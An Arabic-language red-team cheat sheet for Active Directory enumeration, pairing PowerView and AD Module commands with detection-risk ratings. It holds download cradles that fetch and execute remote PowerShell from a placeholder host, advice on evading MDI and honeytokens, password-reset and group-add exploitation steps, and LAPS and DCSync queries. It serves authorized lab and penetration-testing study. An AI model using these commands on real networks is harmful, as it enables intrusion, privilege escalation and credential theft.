# 🛡️ Active Directory Enumeration – Cheat Sheet

> 📝 مرجع لأوامر الـ Enumeration في Active Directory. مقسّم حسب الأداة: **PowerView ⇄ AD Module** جنب بعض، وبعدهم **أدوات تانية**. كل أمر معاه شرح بالعربي وتقييم **OPSEC**.
> ⚠️ للاستخدام في اللابات والاختبارات المصرّح بيها فقط.

## 🕵️ مفتاح تقييم الـ OPSEC

- 🟢 **منخفض** – استعلام LDAP / ADWS عادي، شبه ترافيك الإدارة الطبيعي.
- 🟡 **متوسط** – استعلام واسع أو على objects حساسة (Domain Admins, ACLs, SPNs)؛ ممكن يتسجل في MDI أو SIEM.
- 🔴 **عالي** – بيلف على أجهزة كتير (SMB / RPC / WMI) أو بيعمل تعديل؛ غالبًا بيتكشف (MDI، EDR، Event Logs).

> 💡 **فرق عام في الـ OPSEC بين الأداتين:**
> - **PowerView** سكريبت PowerShell مشهور جدًا ← الـ AMSI و Defender بيعرفوه بالـ signature، وكل أوامره بتتسجل في **Script Block Logging (Event 4104)**. بيكلم الـ DC بـ **LDAP (389)**.
> - **AD Module** DLL موقّعة من مايكروسوفت (`Microsoft.ActiveDirectory.Management.dll`) ← مش بيتمسك كـ malware، وترافيكه بيروح لـ **ADWS (9389)** زي أدوات الإدارة الطبيعية. عيبه إنه مفيهوش أوامر hunting (sessions / local admin / shares).

---

# 1️⃣ تحميل الأدوات (Loading)

## PowerView

[![GitHub](https://img.shields.io/badge/GitHub-PowerShellMafia%2FPowerSploit-181717?logo=github)](https://github.com/PowerShellMafia/PowerSploit/blob/dev/Recon/PowerView.ps1)

```powershell
. C:\AD\Tools\PowerView.ps1
```

📌 **الشرح:** الـ dot sourcing (النقطة في الأول) بيشغّل السكريبت جوه الـ session الحالية، فكل الـ functions بتفضل متاحة.
🕵️ **OPSEC:** 🔴 ملف على الديسك + signature معروف ← Defender بيمسكه غالبًا.

## AD Module

[![GitHub](https://img.shields.io/badge/GitHub-samratashok%2FADModule-181717?logo=github)](https://github.com/samratashok/ADModule)

```powershell
Import-Module C:\AD\Tools\ADModule-master\Microsoft.ActiveDirectory.Management.dll
Import-Module C:\AD\Tools\ADModule-master\ActiveDirectory\ActiveDirectory.psd1
```

📌 **الشرح:** بيستورد الـ Active Directory Module الرسمي من غير ما RSAT يكون متسطب على الجهاز.
🕵️ **OPSEC:** 🟢 DLL موقّعة من مايكروسوفت، مش بتتمسك كـ malware.

```powershell
Get-Command -Module <modulename>
```

📌 **الشرح:** بيعرض كل أوامر موديول معيّن.

## التحميل في الذاكرة (Download Cradles)

> 💡 كل الطرق دي بتنزّل السكريبت من سيرفر HTTP وتنفّذه في الذاكرة من غير ما يتكتب على الديسك. غيّر `<IP>` و `<PORT>`.
> 🕵️ **OPSEC للكل:** 🟡 مش بتسيب ملف على الديسك، بس **AMSI بيفحص المحتوى قبل التنفيذ** و Script Block Logging بيسجّله، فـ PowerView هيتمسك برضه لو الحماية شغالة.

```powershell
iex (New-Object Net.WebClient).DownloadString('http://<IP>/PowerView.ps1')
```

📌 **الشرح:** `Net.WebClient` بينزّل السكريبت كـ string و `iex` بينفّذه. الأشهر وبالتالي الأكتر مراقبة.

```powershell
$ie=New-Object -ComObject InternetExplorer.Application;$ie.visible=$False;$ie.navigate('http://<IP>:<PORT>/powerview.ps1');sleep 5;$response=$ie.Document.body.innerHTML;$ie.quit();iex $response
```

📌 **الشرح:** بيفتح Internet Explorer مخفي، يروح للرابط، يستنى 5 ثواني وياخد المحتوى وينفّذه. الطلب بيطلع من `iexplore.exe` مش `powershell.exe` فممكن يعدّي من proxy بيسمح للمتصفح بس.

```powershell
$h=New-Object -ComObject Msxml2.XMLHTTP;$h.open('GET','http://<IP>:<PORT>/script.ps1',$false);$h.send();iex $h.responseText
```

📌 **الشرح:** COM object بتاع XMLHTTP بيعمل GET (الـ `$false` = synchronous) وبيتنفّذ `responseText`. بيستخدم إعدادات الـ proxy بتاعة النظام.

```powershell
$wr = [System.NET.WebRequest]::Create("http://<IP>:<PORT>/script.ps1");$r = $wr.GetResponse();IEX ([System.IO.StreamReader]($r.GetResponseStream())).ReadToEnd()
```

📌 **الشرح:** request بكلاس `WebRequest`، وبيقرا الـ response stream كله بـ `StreamReader` وينفّذه.

```powershell
iex (iwr "http://<IP>/PowerView.ps1" -UseBasicParsing).Content
```

📌 **الشرح:** `iwr` = `Invoke-WebRequest` (PowerShell v3+). ⚠️ مينفعش تعمل `iex` على ملف `.psd1` (ده manifest مش كود) — استخدمه مع `.ps1` بس.

---

# 2️⃣ PowerView ⇄ AD Module

> 💡 في كل أمر: الأول **PowerView** وبعده **AD Module** المقابل. لو مفيش مقابل مكتوب ❌.
> أسماء PowerView القديمة (`Get-Net*`) والجديدة (`Get-Domain*`) الاتنين شغالين في نسخة الـ dev.

## 🌐 Domain Enumeration

### معلومات الدومين

```powershell
# PowerView
Get-NetDomain                      # أو Get-Domain
Get-NetDomain -Domain <domain>     # دومين تاني

# AD Module
Get-ADDomain
Get-ADDomain -Identity <domain>
```

📌 **الشرح:** اسم الدومين، الـ Forest، الـ DCs، الـ PDC، والـ Parent/Child domains.
🕵️ **OPSEC:** 🟢

### Domain SID

```powershell
# PowerView
Get-DomainSID

# AD Module
(Get-ADDomain).DomainSID
```

📌 **الشرح:** الـ SID بتاع الدومين — مهم في Golden Ticket و SID History.
🕵️ **OPSEC:** 🟢

### Domain Policy

```powershell
# PowerView
Get-DomainPolicy
(Get-DomainPolicy)."SystemAccess"      # Password policy
(Get-DomainPolicy)."KerberosPolicy"    # Kerberos policy

# AD Module
Get-ADDefaultDomainPasswordPolicy
Get-ADFineGrainedPasswordPolicy -Filter *
```

📌 **الشرح:** سياسة الباسوردات (الطول، الـ lockout) وسياسة Kerberos (عمر التذاكر). لازم تعرفها قبل أي Password Spraying. AD Module مفيهوش Kerberos policy بس بيجيب الـ Fine-Grained policies.
🕵️ **OPSEC:** 🟢 (PowerView بيقرا ملف `GptTmpl.inf` من SYSVOL)

### Domain Controllers

```powershell
# PowerView
Get-DomainController

# AD Module
Get-ADDomainController -Filter *
```

📌 **الشرح:** أسماء الـ DCs، الـ IPs، ونظام التشغيل.
🕵️ **OPSEC:** 🟢

---

## 👤 Users Enumeration

### كل اليوزرز

```powershell
# PowerView
Get-DomainUser
Get-DomainUser | select samaccountname,description,pwdlastset,logoncount

# AD Module
Get-ADUser -Filter * -Properties *
Get-ADUser -Filter * -Properties * | select samaccountname,description,pwdlastset,logoncount
```

📌 **الشرح:** كل يوزرز الدومين. `logoncount` قليل أو `pwdlastset` قديم جدًا ممكن يعني **Decoy / Honeytoken account** — ابعد عنه.
🕵️ **OPSEC:** 🟡 سحب كل اليوزرز بكل الخصائص استعلام كبير، و MDI عنده detection لـ "Account enumeration reconnaissance (LDAP)".

### اليوزرز المميزين (AdminCount)

```powershell
# PowerView
Get-NetUser -AdminCount

# AD Module
Get-ADUser -Filter 'adminCount -eq 1' -Properties adminCount
```

📌 **الشرح:** اليوزرز اللي `adminCount=1` — يعني (حاليًا أو قبل كده) أعضاء في جروبات مميزة. أهداف عالية القيمة.
🕵️ **OPSEC:** 🟢

### جروبات اليوزر الحالي

```powershell
# PowerView
Get-DomainUser -Identity "$env:username" | select memberof

# AD Module
Get-ADPrincipalGroupMembership -Identity $env:username | select name
```

📌 **الشرح:** الجروبات اللي اليوزر الحالي عضو فيها مباشرةً.
🕵️ **OPSEC:** 🟢

### البحث في الـ Description

```powershell
# PowerView
Get-DomainUser -LDAPFilter "Description=*built*" | Select name,Description

# AD Module
Get-ADUser -Filter 'Description -like "*built*"' -Properties Description | select name,Description
```

📌 **الشرح:** الأدمنز ساعات بيكتبوا باسوردات في الـ Description. جرّب `*pass*` و `*pwd*`.
🕵️ **OPSEC:** 🟢

### SID History

```powershell
# PowerView
Get-NetUser -LDAPFilter '(sidHistory=*)'

# AD Module
Get-ADUser -LDAPFilter '(sidHistory=*)' -Properties sidHistory
```

📌 **الشرح:** يوزرز عندهم `sidHistory` — ممكن يكون عندهم صلاحيات مخفية من دومين تاني.
🕵️ **OPSEC:** 🟢

### اليوزرز اللي عاملين Logon على جهاز

```powershell
# PowerView
Get-NetLoggedon -ComputerName <servername>

# AD Module
❌ مفيش مقابل (ده استعلام RPC على الجهاز نفسه مش LDAP)
```

📌 **الشرح:** مين عامل logon دلوقتي على جهاز معيّن. **محتاج Local Admin على الجهاز الهدف.**
🕵️ **OPSEC:** 🔴 بيستخدم `NetWkstaUserEnum` (RPC) على الجهاز مباشرةً.

### اليوزرز بالـ WMIC (أصلي في Windows)

```powershell
WMIC.exe useraccount get name,sid
```

📌 **الشرح:** أمر Windows built-in بيعرض الحسابات والـ SIDs. ⚠️ WMIC اتلغى في الإصدارات الحديثة من Windows 11.
🕵️ **OPSEC:** 🟢 / 🟡 (EDRs بتراقب `wmic.exe` كـ LOLBin)

---

## 💻 Computer Enumeration

### كل الأجهزة

```powershell
# PowerView
Get-DomainComputer | select dnshostname,operatingsystem
Get-DomainComputer -Ping            # الأجهزة الشغالة بس

# AD Module
Get-ADComputer -Filter * -Properties DNSHostName,OperatingSystem | select DNSHostName,OperatingSystem
```

📌 **الشرح:** كل الأجهزة في الدومين. `-Ping` بيبعت ping لكل جهاز.
🕵️ **OPSEC:** 🟢 للاستعلام العادي — 🔴 مع `-Ping` (ترافيك على كل الأجهزة).

### أماكن الـ Domain Admins (Sessions)

```powershell
# PowerView
Find-DomainUserLocation                 # أجهزة فيها session لـ Domain Admin
Find-DomainUserLocation -CheckAccess    # + هل إنت Local Admin عليها
Find-DomainUserLocation -Stealth        # File Servers و DFS بس

# AD Module
❌ مفيش مقابل
```

📌 **الشرح:**
- الأول: بيدوّر على الأجهزة اللي فيها Domain Admin عامل login (تقدر تحدد يوزر بـ `-UserIdentity` أو جروب بـ `-UserGroupIdentity`).
- `-CheckAccess`: كمان بيشيّك إنت Local Admin عليها ولا لأ ← لو أيوه، تدخل تسحب credentials الأدمن.
- `-Stealth`: بيركّز على الـ File Servers بس (أهدى).

🕵️ **OPSEC:** 🔴 بيعمل `NetSessionEnum` / `NetWkstaUserEnum` على أجهزة كتير — MDI بيكشفه كـ "User and IP address reconnaissance (SMB)". `-Stealth` 🟡.

---

## 👥 Groups & Members Enumeration

### كل الجروبات

```powershell
# PowerView
Get-DomainGroup | select name
Get-DomainGroup *Admin*

# AD Module
Get-ADGroup -Filter * | select name
Get-ADGroup -Filter 'Name -like "*admin*"' | select name
```

📌 **الشرح:** كل الجروبات، أو اللي في اسمها Admin.
🕵️ **OPSEC:** 🟢

### جروبات يوزر (مباشر ومتداخل)

```powershell
# PowerView
Get-DomainGroup -MemberIdentity "$env:username" | select name

# AD Module – مباشر
Get-ADPrincipalGroupMembership -Identity $env:username | select name

# AD Module – متداخل (Recursive)
function Get-ADPrincipalGroupMembershipRecursive ($SamAccountName)
{
    $groups = @(Get-ADPrincipalGroupMembership -Identity $SamAccountName -ResourceContextServer techsys.corp | select -ExpandProperty distinguishedname)
    $groups
    if ($groups.count -gt 0)
    {
        foreach ($group in $groups)
        {
            Get-ADPrincipalGroupMembershipRecursive $group
        }
    }
}
Get-ADPrincipalGroupMembershipRecursive 'studentuserX'
```

📌 **الشرح:** الـ function بتجيب جروبات اليوزر وتنادي نفسها على كل جروب عشان توصل للـ nested groups ← بتعرف **كل** صلاحياتك الفعلية. غيّر `techsys.corp` لدومينك.
🕵️ **OPSEC:** 🟢

### أعضاء جروب

```powershell
# PowerView
Get-NetGroupMember 'Domain Admins' -Recurse          # أو Get-DomainGroupMember -Identity 'Domain Admins' -Recurse
Get-NetGroupMember 'Administrators' -Recurse
Get-NetGroupMember 'Remote Desktop Users' -Recurse

# AD Module
Get-ADGroupMember -Identity 'Domain Admins' -Recursive
Get-ADGroupMember -Identity 'Administrators' -Recursive
Get-ADGroupMember -Identity 'Remote Desktop Users' -Recursive
```

📌 **الشرح:** أعضاء الجروب بما فيهم الجروبات المتداخلة. `Remote Desktop Users` مفيد لطرق الـ Lateral Movement.
🕵️ **OPSEC:** 🟡 MDI بيكشف enumeration الجروبات الحساسة كـ "Security principal reconnaissance".

### Enterprise Admins (في الـ Root Domain)

```powershell
# PowerView
Get-NetGroupMember -GroupName "Enterprise Admins" -Domain <ROOTDOMAIN>

# AD Module
Get-ADGroupMember -Identity 'Enterprise Admins' -Server <ROOTDOMAIN>
```

📌 **الشرح:** الجروب ده موجود بس في **Root Domain** الـ Forest، فلازم تحدد الدومين.
🕵️ **OPSEC:** 🟡

---

## 📂 Shares Enumeration

```powershell
# PowerView
Find-DomainShare -CheckShareAccess
Invoke-ShareFinder -ExcludeStandard -ExcludePrint -ExcludeIPC -Verbose
Invoke-FileFinder -Verbose
Get-NetFileServer

# AD Module
❌ مفيش مقابل (ده SMB مش LDAP)

# Windows built-in
net view \\euvendor-dc.euvendor.local\
```

📌 **الشرح:**
- `Find-DomainShare -CheckShareAccess`: كل الـ shares في الدومين اللي تقدر تقراها.
- `Invoke-ShareFinder`: الاسم القديم، والـ flags بتشيل `C$` و `ADMIN$` والطابعات و `IPC$`.
- `Invoke-FileFinder`: بيدوّر جوه الـ shares على ملفات حساسة (passwords, config ...).
- `Get-NetFileServer`: الـ File Servers من خصائص اليوزرز (homeDirectory, profilePath).
- `net view`: الـ shares على جهاز واحد.

🕵️ **OPSEC:** 🔴 بيتصل بـ SMB على كل أجهزة الدومين. `Get-NetFileServer` 🟢 (LDAP بس). `net view` على جهاز واحد 🟡.

### PowerHuntShares – تقرير كامل للـ shares

[![GitHub](https://img.shields.io/badge/GitHub-NetSPI%2FPowerHuntShares-181717?logo=github)](https://github.com/NetSPI/PowerHuntShares)

```powershell
# اكتب السيرفرات المستهدفة في ملف (من غير الـ DC عشان الـ OPSEC)
cat C:\AD\Tools\servers.txt
Import-Module C:\AD\Tools\PowerHuntShares.psm1
Invoke-HuntSMBShares -NoPing -OutputDirectory C:\AD\Tools\ -HostList C:\AD\Tools\servers.txt
```

📌 **الشرح:** بيلف على السيرفرات اللي في الملف بس، ويطلّع **تقرير HTML** فيه كل share والصلاحيات عليه مصنّفة حسب الخطورة (Critical/High/Medium)، وكمان **ShareGraph** بيرسم مين ليه صلاحية على إيه.
🕵️ **OPSEC:** 🟡 أهدى من `Find-DomainShare` لأنك بتحدد الأهداف بإيدك، و **استبعاد الـ DC** بيقلّل فرصة كشف MDI.

---

## 🗂️ OU & GPO Enumeration

> ⚠️ الـ AD Module **مفيهوش** أوامر GPO — دي في موديول `GroupPolicy` (محتاج RSAT). المقابل هنا بالـ LDAP عن طريق `Get-ADObject`.

### الـ OUs

```powershell
# PowerView
Get-DomainOU

# AD Module
Get-ADOrganizationalUnit -Filter * -Properties *
```

📌 **الشرح:** كل الـ Organizational Units.
🕵️ **OPSEC:** 🟢

### الأجهزة جوه OU معيّن

```powershell
# PowerView
(Get-DomainOU -Identity MailMgmt).distinguishedname | %{Get-DomainComputer -SearchBase $_} | select name

# AD Module
Get-ADComputer -Filter * -SearchBase (Get-ADOrganizationalUnit -Filter 'Name -eq "MailMgmt"').DistinguishedName | select name
```

📌 **الشرح:** كل الأجهزة اللي جوه OU اسمه `MailMgmt`.
🕵️ **OPSEC:** 🟢

### كل الـ GPOs

```powershell
# PowerView
Get-DomainGPO | select displayname,gpcfilesyspath

# AD Module
Get-ADObject -SearchBase "CN=Policies,CN=System,$((Get-ADDomain).DistinguishedName)" -Filter 'objectClass -eq "groupPolicyContainer"' -Properties displayName,gPCFileSysPath | select displayName,gPCFileSysPath
```

📌 **الشرح:** كل الـ GPOs ومسارها في SYSVOL.
🕵️ **OPSEC:** 🟢

### الـ GPOs المطبقة على جهاز

```powershell
# PowerView
Get-NetGPO -ComputerName <ComputerName> | select displayname

# AD Module
❌ مفيش مقابل مباشر (في RSAT: Get-GPResultantSetOfPolicy)
```

📌 **الشرح:** الـ GPOs اللي بتتطبق على جهاز معيّن (حسب الـ OU والـ Site بتوعه).
🕵️ **OPSEC:** 🟢

### الـ GPOs المربوطة بـ OU

```powershell
# PowerView
Get-NetGPO -ADSpath 'LDAP://PDC.WARGREY.MON/DC=WARGREY,DC=MON'
(Get-DomainOU -Identity "OUNAME").gplink | Select-String "{.*?}" -AllMatches | % { $_.Matches.Value } | % { Get-DomainGPO -Identity $_ } | select DisplayName

# AD Module
(Get-ADOrganizationalUnit -Filter 'Name -eq "OUNAME"' -Properties gPLink).gPLink | Select-String "{.*?}" -AllMatches | % { $_.Matches.Value } | % { Get-ADObject -Filter "Name -eq '$_'" -Properties displayName } | select displayName
```

📌 **الشرح:** خاصية `gPLink` في الـ OU فيها الـ GUIDs بتاعة الـ GPOs المربوطة. الأمر بيطلّعها بالـ regex ويجيب اسم كل GPO.
🕵️ **OPSEC:** 🟢

### الـ OUs اللي GPO معيّن بيتطبق عليها

```powershell
# PowerView
Get-DomainOU -GPLink '<GPO-GUID>' | select name

# AD Module
Get-ADOrganizationalUnit -Filter * -Properties gPLink | ?{ $_.gPLink -match '<GPO-GUID>' } | select name
```

📌 **الشرح:** بتعرف GPO معيّن مربوط بأنهي OUs (جيب الـ GUID من `Get-DomainGPO`). ⚠️ الأمر الأصلي `Get-DomainOU | Get-DomainGPO | ...` مش بيعمل كده، فاتستبدل.
🕵️ **OPSEC:** 🟢

### GPOs بتدّي Local Admin (Restricted Groups)

```powershell
# PowerView
Get-DomainGPOLocalGroup
Get-DomainGPOComputerLocalGroupMapping -ComputerIdentity <ComputerName>   # القديم: Find-GPOComputerAdmin
Get-DomainGPOUserLocalGroupMapping -Identity <user> -Verbose               # القديم: Find-GPOLocation

# AD Module
❌ مفيش مقابل
```

📌 **الشرح:**
- `Get-DomainGPOLocalGroup`: الـ GPOs اللي بتضيف جروبات دومين لجروبات محلية على الأجهزة.
- `...ComputerLocalGroupMapping`: مين Local Admin على الجهاز ده عن طريق GPO.
- `...UserLocalGroupMapping`: اليوزر ده Local Admin على أنهي أجهزة عن طريق GPO.

🕵️ **OPSEC:** 🟢 (LDAP + قراءة ملفات من SYSVOL)

### صلاحيات على GPOs

```powershell
# PowerView
Get-DomainGPO | Get-DomainObjectAcl -ResolveGUIDs | ?{$_.SecurityIdentifier -eq (ConvertTo-SID "<target>")}

# AD Module
Get-ADObject -SearchBase "CN=Policies,CN=System,$((Get-ADDomain).DistinguishedName)" -Filter 'objectClass -eq "groupPolicyContainer"' -Properties displayName | %{ $n=$_.displayName; (Get-Acl "AD:\$($_.DistinguishedName)").Access | ?{$_.IdentityReference -match "<target>"} | select @{n='GPO';e={$n}},IdentityReference,ActiveDirectoryRights }
```

📌 **الشرح:** لو ليك صلاحية تعديل على GPO ← تقدر تنفّذ كود على كل الأجهزة اللي بيتطبق عليها.
🕵️ **OPSEC:** 🟡

### فلاتر الـ WMI (WMI Filters) على الـ GPOs

```powershell
# PowerView — كل الـ WMI Filters الموجودة + نص الاستعلام (WQL) بتاعها
Get-DomainObject -LDAPFilter '(objectClass=msWMI-Som)' -Properties msWMI-Name,msWMI-Parm2

# أنهي GPO مربوط بأنهي WMI Filter
Get-DomainGPO -Properties displayname,gpcwmifilter | ?{$_.gpcwmifilter} | select displayname,gpcwmifilter

# AD Module / GroupPolicy module
(Get-GPO -All) | ?{$_.WmiFilter} | select DisplayName,@{N='Filter';E={$_.WmiFilter.Name}}
```

📌 **الشرح:** الـ WMI Filter بيحدد **إيه الأجهزة اللي فعليًا بيتطبق عليها الـ GPO**، على أساس استعلام WQL بيتنفّذ على كل جهاز (مثلاً "بس لو Windows Server" أو "بس لو IP معيّن"). ده مهم لإنك ممكن تلاقي GPO فيه حاجة حلوة (GPP password، أو Restricted Group بتدّي Local Admin) بس هي أصلًا مش بتتطبق إلا على جزء صغير من الأجهزة حسب الفلتر ده — يعني يضيق قائمة الأهداف بدقة بدل ما تعتمد على بنية الـ OU بس. ولو لقيت صلاحية تعديل (GenericWrite) على object الفلتر نفسه (مش GPO)، تقدر توسّع/تضيّق مين بيستلم GPO حساس — نفس خطورة تعديل الـ GPO مباشرةً.
🕵️ **OPSEC:** 🟢 القراءة، 🔴 أي تعديل على نص الاستعلام.

### نقل Object لـ OU تاني ⚠️ (تعديل)

```powershell
# PowerView
Set-DomainObject ...   ❌ مفيش أمر نقل مباشر

# AD Module
Move-ADObject -Identity "CN=adconnectadmin,OU=Hybrid,DC=us,DC=techcorp,DC=local" -TargetPath "OU=HybridConnect,DC=us,DC=techcorp,DC=local"
```

📌 **الشرح:** بينقل يوزر من OU لـ OU تاني — بيستخدم لما عايز يوزر يتطبق عليه GPO أو صلاحيات OU تاني. **ده تعديل مش enumeration.**
🕵️ **OPSEC:** 🔴 بيعمل Event 5139 (Directory Service Object Moved) لو الـ auditing شغال.

---

## 🔐 ACLs Enumeration

> 💡 في AD Module بتستخدم `Get-Acl` على الـ PSDrive `AD:` اللي بيتعمل تلقائي لما تستورد الموديول. الـ ACEs بتبقى بالـ GUID مش بالاسم.

### 🗺️ خريطة الصلاحيات الخطيرة (ACL Mindmap)

| الصلاحية | على User | على Group | على Computer | على Domain |
|---|---|---|---|---|
| **GenericAll** | Reset Password، Targeted Kerberoast، Shadow Credentials | Add Members | RBCD، Shadow Credentials، قراءة LAPS | DCSync |
| **GenericWrite** | Targeted Kerberoast، Logon Script، Shadow Creds | Add Members | RBCD، Shadow Creds | — |
| **WriteDacl** | تدّي نفسك GenericAll | تدّي نفسك GenericAll | تدّي نفسك GenericAll | تدّي نفسك DCSync |
| **AllExtendedRights** | Reset Password | — | قراءة LAPS | DCSync |
| **WriteOwner** | تبقى Owner ← WriteDacl | نفس الكلام | نفس الكلام | نفس الكلام |

### ACL بتاع Object (مين ليه صلاحية عليه)

```powershell
# PowerView
Get-DomainObjectAcl -Identity <AccountName> -ResolveGUIDs
Get-ObjectAcl -SamAccountName "USER" -ResolveGUIDs        # الاسم القديم

# AD Module
(Get-Acl "AD:\$((Get-ADUser <AccountName>).DistinguishedName)").Access
(Get-Acl "AD:\$((Get-ADGroup <GroupName>).DistinguishedName)").Access
```

📌 **الشرح:** كل الـ ACEs على اليوزر/الجروب — **مين ليه صلاحيات على الـ object ده**. `-ResolveGUIDs` بيحوّل الـ GUIDs لأسماء زي `User-Force-Change-Password`.
🕵️ **OPSEC:** 🟢 على object واحد.

### ACL مع اسم صاحب الصلاحية

```powershell
# PowerView
Get-DomainObjectAcl -Identity "USERORGROUP" -ResolveGUIDs |
ForEach-Object {
    $_ | Add-Member -NotePropertyName IdentityName -NotePropertyValue (ConvertFrom-SID $_.SecurityIdentifier) -Force
    $_
} | Select IdentityName, SecurityIdentifier, ActiveDirectoryRights, AceQualifier, ObjectAceType

# AD Module (الاسم موجود أصلًا في IdentityReference)
(Get-Acl "AD:\$((Get-ADUser USERORGROUP).DistinguishedName)").Access | select IdentityReference,ActiveDirectoryRights,AccessControlType,ObjectType
```

📌 **الشرح:** بيضيف عمود `IdentityName` فيه اسم صاحب الصلاحية بدل الـ SID. في AD Module الاسم بييجي جاهز في `IdentityReference`.
🕵️ **OPSEC:** 🟢

### ACL عن طريق جزء من الـ DN

```powershell
# PowerView
Get-ObjectAcl -ADSprefix 'CN=Administrator,CN=Users' -Verbose

# AD Module
(Get-Acl "AD:\CN=Administrator,CN=Users,$((Get-ADDomain).DistinguishedName)").Access
```

📌 **الشرح:** الـ ACL بتاع object عن طريق الـ Distinguished Name بتاعه.
🕵️ **OPSEC:** 🟢

### البحث عن ACLs خطيرة في الدومين كله

```powershell
# PowerView
Find-InterestingDomainAcl -ResolveGUIDs        # القديم: Invoke-ACLScanner -ResolveGUIDs
Invoke-ACLScanner -ResolveGUIDs | ?{$_.IdentityReferenceName -match "RDPusers"}
Invoke-ACLScanner -ResolveGUIDs | select ObjectDN,ActiveDirectoryRights,IdentityReferenceName

# AD Module
❌ مفيش مقابل جاهز (لازم تلف على كل object بـ Get-Acl بنفسك)
```

📌 **الشرح:** بيدوّر على GenericAll و WriteDACL و WriteOwner و GenericWrite على objects ليها قيمة — **مين ليه صلاحيات على إيه ويقدر يهاجم بيها**. السطر التاني بيفلتر على جروب `RDPUsers`.
🕵️ **OPSEC:** 🟡 / 🔴 بيقرا الـ `nTSecurityDescriptor` لكل objects الدومين — استعلام ضخم.

### صلاحياتي أنا على objects تانية

```powershell
# PowerView
Invoke-ACLScanner -ResolveGUIDs | ?{$_.IdentityReferenceName -match $env:USERNAME}

# صلاحياتي على كل اليوزرز / الجروبات / الأجهزة
Get-DomainUser     | Get-DomainObjectAcl -ResolveGUIDs | ?{$_.SecurityIdentifier -eq (ConvertTo-SID $env:USERNAME)}
Get-DomainGroup    | Get-DomainObjectAcl -ResolveGUIDs | ?{$_.SecurityIdentifier -eq (ConvertTo-SID $env:USERNAME)}
Get-DomainComputer | Get-DomainObjectAcl -ResolveGUIDs | ?{$_.SecurityIdentifier -eq (ConvertTo-SID $env:USERNAME)}

# AD Module
$me = "$env:USERDOMAIN\$env:USERNAME"
Get-ADUser     -Filter * | %{ $dn=$_.DistinguishedName; (Get-Acl "AD:\$dn").Access | ?{$_.IdentityReference -eq $me} | select @{n='Object';e={$dn}},ActiveDirectoryRights,ObjectType }
Get-ADGroup    -Filter * | %{ $dn=$_.DistinguishedName; (Get-Acl "AD:\$dn").Access | ?{$_.IdentityReference -eq $me} | select @{n='Object';e={$dn}},ActiveDirectoryRights,ObjectType }
Get-ADComputer -Filter * | %{ $dn=$_.DistinguishedName; (Get-Acl "AD:\$dn").Access | ?{$_.IdentityReference -eq $me} | select @{n='Object';e={$dn}},ActiveDirectoryRights,ObjectType }
```

📌 **الشرح:** اليوزرز / الجروبات / الأجهزة اللي **اليوزر الحالي** ليه صلاحية عليهم (الأوامر دي أقصر من النسخة الأصلية وبتعمل نفس الحاجة). ⚠️ مش بيشمل الصلاحيات اللي جاية لك عن طريق جروب — كرّر الأمر بأسماء جروباتك.
🕵️ **OPSEC:** 🟡 / 🔴 (بيقرا ACL كل objects النوع ده)

### استغلال الصلاحيات ⚠️ (تعديل)

```powershell
# GenericAll / User-Force-Change-Password على يوزر → غيّر الباسورد
net user iisvc <password> /domain
Set-ADAccountPassword -Identity iisvc -Reset -NewPassword (ConvertTo-SecureString '<password>' -AsPlainText -Force)   # AD Module

# GenericAll / WriteMembers على جروب → ضيف نفسك
net group <targetGroup> <your user> /add /domain
Add-ADGroupMember -Identity <targetGroup> -Members <your user>   # AD Module
```

📌 **الشرح:** خطوات الاستغلال بعد ما تلاقي الصلاحية. `GenericWrite` على **جهاز** ← تقدر تعمل Resource-Based Constrained Delegation (RBCD).
🕵️ **OPSEC:** 🔴 Events 4724 (password reset) و 4728 / 4732 / 4756 (إضافة لجروب) — وإضافة لجروب حساس بتعمل alert فوري غالبًا.

### مين يقدر يقرأ باسوردات LAPS

```powershell
# PowerView
Get-DomainOU | Get-DomainObjectAcl -ResolveGUIDs | Where-Object {($_.ObjectAceType -like 'ms-Mcs-AdmPwd') -and ($_.ActiveDirectoryRights -match 'ReadProperty')} | ForEach-Object {$_ | Add-Member NoteProperty 'IdentityName' $(ConvertFrom-SID $_.SecurityIdentifier); $_}

# AD Module – الأجهزة اللي إنت نفسك تقدر تقرا باسوردها
Get-ADComputer -Filter * -Properties ms-Mcs-AdmPwd | ?{ $_.'ms-Mcs-AdmPwd' } | select Name,ms-Mcs-AdmPwd
```

📌 **الشرح:** خاصية `ms-Mcs-AdmPwd` فيها باسورد الـ Local Admin بتاع LAPS **clear text**. أمر PowerView بيعرض **مين** يقدر يقراها، وأمر AD Module بيعرض الباسوردات اللي **إنت** تقدر تقراها فعلًا. (Windows LAPS الجديد بيستخدم `msLAPS-Password`)
🕵️ **OPSEC:** 🟡 قراءة `ms-Mcs-AdmPwd` ممكن تتسجل (Event 4662) لو الـ auditing متظبط عليها.

### مين عنده صلاحيات DCSync

```powershell
# PowerView
Get-DomainObjectAcl -SearchBase "DC=<domain>,DC=<local>" -SearchScope Base -ResolveGUIDs |
  ?{ $_.ObjectAceType -like "*DS-Replication-*" } |
  ForEach-Object {
      $_ | Add-Member -NotePropertyName IdentityName -NotePropertyValue (ConvertFrom-SID $_.SecurityIdentifier) -Force
      $_
  } | Select-Object ObjectDN, IdentityName, SecurityIdentifier, ActiveDirectoryRights, ObjectAceType |
  Out-File -FilePath .\Enumrations\DC-SYNC.txt

# AD Module
(Get-Acl "AD:\$((Get-ADDomain).DistinguishedName)").Access |
  ?{ $_.ObjectType -in '1131f6aa-9c07-11d1-f79f-00c04fc2dcd2','1131f6ad-9c07-11d1-f79f-00c04fc2dcd2' } |
  select IdentityReference,ObjectType
```

📌 **الشرح:** بيجيب مين عنده `DS-Replication-Get-Changes` (`1131f6aa...`) و `DS-Replication-Get-Changes-All` (`1131f6ad...`) على الدومين. اللي معاه الاتنين يقدر يعمل **DCSync** ويسحب hashes كل اليوزرز بما فيهم krbtgt.
🕵️ **OPSEC:** 🟢 قراءة ACL واحد (الـ DCSync نفسه بعد كده 🔴).

### صلاحيات دوميني على دومين تاني (Cross-Domain)

```powershell
# PowerView
Get-DomainObjectAcl -Domain <TargetDomain> -ResolveGUIDs | ?{$_.SecurityIdentifier -like '<CurrentDomainSID>-*'} | %{$_ | Add-Member -NotePropertyName Identity -NotePropertyValue (ConvertFrom-SID $_.SecurityIdentifier) -PassThru}

# AD Module
$sid = (Get-ADDomain).DomainSID.Value
Get-ADObject -Filter * -Server <TargetDomain> | %{ $dn=$_.DistinguishedName; (Get-Acl "AD:\$dn").Access | ?{ $_.IdentityReference -like "$env:USERDOMAIN\*" -or $_.IdentityReference -like "$sid-*" } | select @{n='Object';e={$dn}},IdentityReference,ActiveDirectoryRights }
```

